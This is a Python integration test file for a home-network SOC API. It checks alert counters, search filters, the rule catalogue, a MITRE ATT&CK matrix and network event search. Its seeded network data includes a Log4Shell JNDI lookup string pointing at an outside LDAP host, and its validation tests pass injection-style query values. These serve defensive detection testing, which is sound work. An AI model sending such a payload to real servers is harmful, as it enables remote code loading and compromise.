"""SOC view API: Professional-mode only, counters, search filters, rule catalogue."""

from __future__ import annotations

from tests.integration.test_api import api, full_access  # noqa: F401 - fixture reuse

from sentrypi.core.models import Alert, Detection, Severity


def _seed(ctx) -> float:
    now = ctx.clock.now()
    rows = [
        ("al-a", now - 30, Severity.CRITICAL, "snort", "1:1000030", "SENTRYPI Log4Shell exploit attempt", "cam"),
        ("al-b", now - 90, Severity.HIGH, "rules", "SR-09", "Outbound port scan on plug", "plug"),
        ("al-c", now - 400, Severity.MEDIUM, "rules", "SR-14", "Cleartext protocol on tv", "tv"),
        ("al-d", now - 7200, Severity.LOW, "rules", "SR-16", "Device goes silent on tv", "tv"),
    ]
    for alert_id, ts, sev, source, rule, title, device in rows:
        alert = Alert(
            alert_id=alert_id, ts=ts, severity=sev, title=title, source=source,
            device_id=f"dev-{device}", device_name=device, rule_id=rule,
            evidence={"dst_ip": "198.51.100.7"},
        )
        # Through the pipeline, as a real alert would arrive, so it gets its category.
        ctx.pipeline.submit(Detection(alert=alert, dedup_key=alert_id), now=ts, cooldown_s=0)
    return now


def _pro(client):
    headers = full_access(client)
    assert client.post("/api/v1/settings/mode", json={"mode": "pro"}, headers=headers).status_code == 200
    return headers


def test_soc_refuses_home_mode(api):  # noqa: F811
    client, _ctx = api
    headers = full_access(client)
    for path in ("/api/v1/soc/overview", "/api/v1/soc/alerts", "/api/v1/soc/rules"):
        resp = client.get(path, headers=headers)
        assert resp.status_code == 403, path
        assert resp.get_json()["error"]["code"] == "pro_mode_required"


def test_soc_requires_login(api):  # noqa: F811
    client, _ctx = api
    assert client.get("/api/v1/soc/overview").status_code == 401


def test_overview_counts_and_timeline(api):  # noqa: F811
    client, ctx = api
    headers = _pro(client)
    _seed(ctx)
    body = client.get("/api/v1/soc/overview?window=1h", headers=headers).get_json()
    assert body["by_severity"]["critical"] == 1
    assert body["by_severity"]["low"] == 0  # 2 hours old: outside the window
    assert body["total"] == 3
    assert body["last_5m"] == 2
    assert body["by_source"] == {"rules": 2, "snort": 1}
    assert body["by_category"]["exploitation"] == 1
    assert body["by_category"]["reconnaissance"] == 1
    timeline = body["timeline"]
    assert timeline["bucket_s"] == 60 and len(timeline["series"]["critical"]) == 60
    assert sum(timeline["series"]["critical"]) == 1
    assert timeline["series"]["critical"][-1] == 1  # 30 s ago: the newest bar
    assert sum(timeline["series"]["other"]) == 1
    assert body["top_rules"][0]["count"] == 1
    assert {s["id"] for s in body["sensors"]} >= {"rules", "snort", "suricata", "zeek"}
    day = client.get("/api/v1/soc/overview?window=24h", headers=headers).get_json()
    assert day["total"] == 4
    assert client.get("/api/v1/soc/overview?window=2y", headers=headers).status_code == 400


def test_alert_search_filters(api):  # noqa: F811
    client, ctx = api
    headers = _pro(client)
    now = _seed(ctx)

    def ids(query: str) -> list[str]:
        resp = client.get(f"/api/v1/soc/alerts?{query}", headers=headers)
        assert resp.status_code == 200, resp.get_json()
        return [a["alert_id"] for a in resp.get_json() if a["alert_id"].startswith("al-")]

    assert ids("") == ["al-a", "al-b", "al-c", "al-d"]
    assert ids("min_severity=high") == ["al-a", "al-b"]
    assert ids("source=snort") == ["al-a"]
    assert ids("category=reconnaissance") == ["al-b"]
    assert ids("q=tv") == ["al-c", "al-d"]
    assert ids("q=100%25") == []  # a literal % is not a wildcard
    assert ids("rule_id=SR-14") == ["al-c"]
    assert ids(f"since={now - 100}") == ["al-a", "al-b"]
    assert ids(f"before={now - 100}&limit=1") == ["al-c"]
    client.post("/api/v1/alerts/al-b/status", json={"status": "resolved"}, headers=headers)
    assert ids("status=open") == ["al-a", "al-c", "al-d"]
    assert ids("status=resolved") == ["al-b"]
    first = client.get("/api/v1/soc/alerts?source=snort", headers=headers).get_json()[0]
    assert first["mitre"] == ["T1190"]  # from the catalogue, Snort output has none
    assert first["evidence"]["soc_category"] == "exploitation"
    for bad in ("min_severity=urgent", "status=bogus", "category=x", "limit=0", "since=abc", "source=a;b"):
        assert client.get(f"/api/v1/soc/alerts?{bad}", headers=headers).status_code == 400, bad


def test_rule_catalogue_with_hits(api):  # noqa: F811
    client, ctx = api
    headers = _pro(client)
    _seed(ctx)
    body = client.get("/api/v1/soc/rules", headers=headers).get_json()
    rules = {r["rule_id"]: r for r in body["rules"]}
    assert len(rules) == len(ctx.rules.specs) + len(ctx.soc_catalog.signatures)
    assert rules["1:1000030"]["hits_24h"] == 1
    assert rules["1:1000030"]["state"] == "off"  # no signature engine is enabled in tests
    assert rules["1:1000030"]["mitre_detail"][0]["tactic"] == "Initial Access"
    assert rules["SR-16"]["hits_24h"] == 1 and rules["SR-16"]["hits_7d"] == 1
    assert "exploitation" in body["categories"]


def test_attack_matrix_and_technique(api):  # noqa: F811
    client, ctx = api
    _seed(ctx)
    headers = _pro(client)
    resp = client.get("/api/v1/soc/attack", headers=headers)
    assert resp.status_code == 200
    body = resp.get_json()
    assert body["detected"] > 10 and body["library"]["techniques"] > 700
    cells = {t["id"]: t for col in body["matrix"] for t in col["techniques"]}
    assert cells["T1190"]["hits_7d"] >= 1, "the seeded Log4Shell alert counts"
    assert any(r["rule_id"] == "1:1000030" for r in cells["T1190"]["rules"])
    ics = client.get("/api/v1/soc/attack?domain=ics", headers=headers).get_json()
    assert ics["domain"] == "ics" and ics["detected"] >= 5
    assert client.get("/api/v1/soc/attack?domain=mobile", headers=headers).status_code == 400

    tech = client.get("/api/v1/soc/attack/T1190", headers=headers).get_json()
    assert tech["name"] == "Exploit Public-Facing Application"
    assert tech["recent_alerts"] and tech["rules"] and tech["mitigations"]
    assert client.get("/api/v1/soc/attack/T9999", headers=headers).status_code == 404
    assert client.get("/api/v1/soc/attack/drop%20table", headers=headers).status_code == 400

    found = client.get("/api/v1/soc/alerts?technique=T1190", headers=headers).get_json()
    assert [a["alert_id"] for a in found] == ["al-a"]
    assert client.get("/api/v1/soc/alerts?technique=x", headers=headers).status_code == 400


def test_attack_refuses_home_mode(api):  # noqa: F811
    client, _ctx = api
    headers = full_access(client)
    assert client.get("/api/v1/soc/attack", headers=headers).status_code == 403
    assert client.get("/api/v1/soc/attack/T1110", headers=headers).status_code == 403


def _seed_network(ctx, now: float) -> None:
    ctx.network_events.insert_many([
        {"ts": now - 35, "kind": "conn", "uid": "Cabc123", "src_ip": "198.51.100.7", "src_port": 50008,
         "dst_ip": "192.168.1.20", "dst_port": 8080, "proto": "tcp", "service": "http",
         "summary": "tcp/http 198.51.100.7:50008 → 192.168.1.20:8080", "data": {"conn_state": "SF"}},
        {"ts": now - 31, "kind": "http", "uid": "Cabc123", "src_ip": "198.51.100.7", "src_port": 50008,
         "dst_ip": "192.168.1.20", "dst_port": 8080, "proto": None, "service": "http",
         "summary": "GET cam/?q=${jndi:ldap://198.51.100.7/a}", "data": {"method": "GET"}},
        {"ts": now - 20, "kind": "dns", "uid": "Cdns999", "src_ip": "192.168.1.30", "src_port": 5353,
         "dst_ip": "192.168.1.1", "dst_port": 53, "proto": "udp", "service": "dns",
         "summary": "DNS A example.com → 93.184.216.34", "data": {}},
        {"ts": now - 3600 * 3, "kind": "conn", "uid": "Cold001", "src_ip": "198.51.100.7", "src_port": 1,
         "dst_ip": "192.168.1.20", "dst_port": 22, "proto": "tcp", "service": None,
         "summary": "old", "data": {}},
    ])


def test_network_search(api):  # noqa: F811
    client, ctx = api
    headers = _pro(client)
    now = ctx.clock.now()
    _seed_network(ctx, now)

    def uids(query: str) -> list[str]:
        resp = client.get(f"/api/v1/soc/network?{query}", headers=headers)
        assert resp.status_code == 200, resp.get_json()
        return [e["uid"] for e in resp.get_json()["events"]]

    body = client.get("/api/v1/soc/network", headers=headers).get_json()
    assert body["counts_1h"] == {"conn": 1, "http": 1, "dns": 1}
    assert len(body["events"]) == 4 and body["events"][0]["kind"] == "dns"  # newest first
    assert uids("kind=dns") == ["Cdns999"]
    assert uids("kind=conn,http&ip=192.168.1.20&since=" + str(now - 600)) == ["Cabc123", "Cabc123"]
    assert uids("q=jndi") == ["Cabc123"]
    assert uids("uid=Cold001") == ["Cold001"]
    for bad in ("kind=smtp", "ip=not-an-ip", "uid=a;b", "limit=0", "since=nan"):
        assert client.get(f"/api/v1/soc/network?{bad}", headers=headers).status_code == 400, bad


def test_alert_network_evidence(api):  # noqa: F811
    client, ctx = api
    headers = _pro(client)
    now = ctx.clock.now()
    alert = Alert(
        alert_id="al-net", ts=now - 30, severity=Severity.CRITICAL, title="Log4Shell", source="suricata",
        rule_id="1:1000030",
        evidence={"src_ip": "198.51.100.7", "src_port": 50008, "dst_ip": "192.168.1.20", "dst_port": 8080},
    )
    ctx.pipeline.submit(Detection(alert=alert, dedup_key="al-net"), now=alert.ts, cooldown_s=0)
    _seed_network(ctx, now)
    body = client.get("/api/v1/soc/alerts/al-net/network", headers=headers).get_json()
    assert body["ips"] == ["198.51.100.7", "192.168.1.20"]
    kinds = [(e["kind"], e["matches_alert"]) for e in body["events"]]
    assert kinds == [("http", True), ("conn", True)], "the 3-hour-old record is outside the window"
    wide = client.get("/api/v1/soc/alerts/al-net/network?minutes=60", headers=headers).get_json()
    assert len(wide["events"]) == 2
    assert client.get("/api/v1/soc/alerts/al-net/network?minutes=0", headers=headers).status_code == 400
    assert client.get("/api/v1/soc/alerts/nope/network", headers=headers).status_code == 404


def test_network_refuses_home_mode(api):  # noqa: F811
    client, _ctx = api
    headers = full_access(client)
    assert client.get("/api/v1/soc/network", headers=headers).status_code == 403
    assert client.get("/api/v1/soc/alerts/x/network", headers=headers).status_code == 403
